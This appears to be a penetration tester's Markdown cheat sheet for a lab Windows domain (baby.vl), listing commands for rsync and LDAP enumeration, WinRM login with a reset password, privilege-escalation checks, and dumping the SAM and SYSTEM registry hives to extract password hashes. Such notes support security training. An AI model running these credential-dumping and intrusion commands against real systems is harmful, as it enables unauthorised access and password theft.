### Rsync (871)
```
# Retrieve shares
rsync rsync://10.129.101.0/ --list-only
# List files in share
rsync rsync://10.129.101.0/<share_name> --list-only
```

### ldap
```
ldapdomaindump — ldapdomaindump -u user -p pass dc-ip . 
windapsearch — windapsearch -h dc.example.com -u 'domain\\user' -p 'Passw0rd' . 
enum4linux — enum4linux -a target . 
nmap (LDAP NSE) — nmap -p 389 --script ldap-search,ldap-rootdse target . 
SharpHound (BloodHound collector) — run SharpHound to collect LDAP data for BloodHound ingestion.

# Using windapsearch
windapsearch -m users --dc 10.129.234.71 --port 389 --full
# Enumerate retrieve all users description to find sensitive info, and send it to AI
windapsearch -m users --dc 10.129.234.71 --port 389 --full | grep -E "^description"
# Get all objects, not only users, to find other account to authenticate against
windapsearch -m custom --dc 10.129.234.71 --port 389 --filter "(objectClass=*)" --attrs dn
```

### Compromise users
```
# Connect using WinRM
evil-winrm -i baby.vl -u caroline.robinson -p NewPass123
```

```
# Password reset
smbpasswd -U BABY/caroline.robinson -r baby.vl
```

### Elevate privileges
#### Local computer
```
# List privileges
# built-in
whoami /priv
whoami /groups

# PowerShell - groups (current token)
([System.Security.Principal.WindowsIdentity]::GetCurrent()).Groups | % { $_.Translate([System.Security.Principal.NTAccount]) }

# PowerUp (PowerShell Empire / PowerSploit style)
Import-Module .\PowerUp.ps1; Invoke-AllChecks

# WinPEAS (PEAS family)
.\winPEAS.bat

# Seatbelt
.\Seatbelt.exe -group=privs

# SharpHound (BloodHound collector)
.\SharpHound.exe -c All
```

##### Dump hash database
Prerequisite : 
- SeBackupPrivilege
- SeRestorePrivilege

```
# Within Evil-WinRM
reg save hklm\system .\system
reg save hklm\sam.\sam
download sam
download system

# Outside Evil-WinRM, use one of the commands below
samdump2 system sam
impacket-secretsdump -sam sam -system system LOCAL
```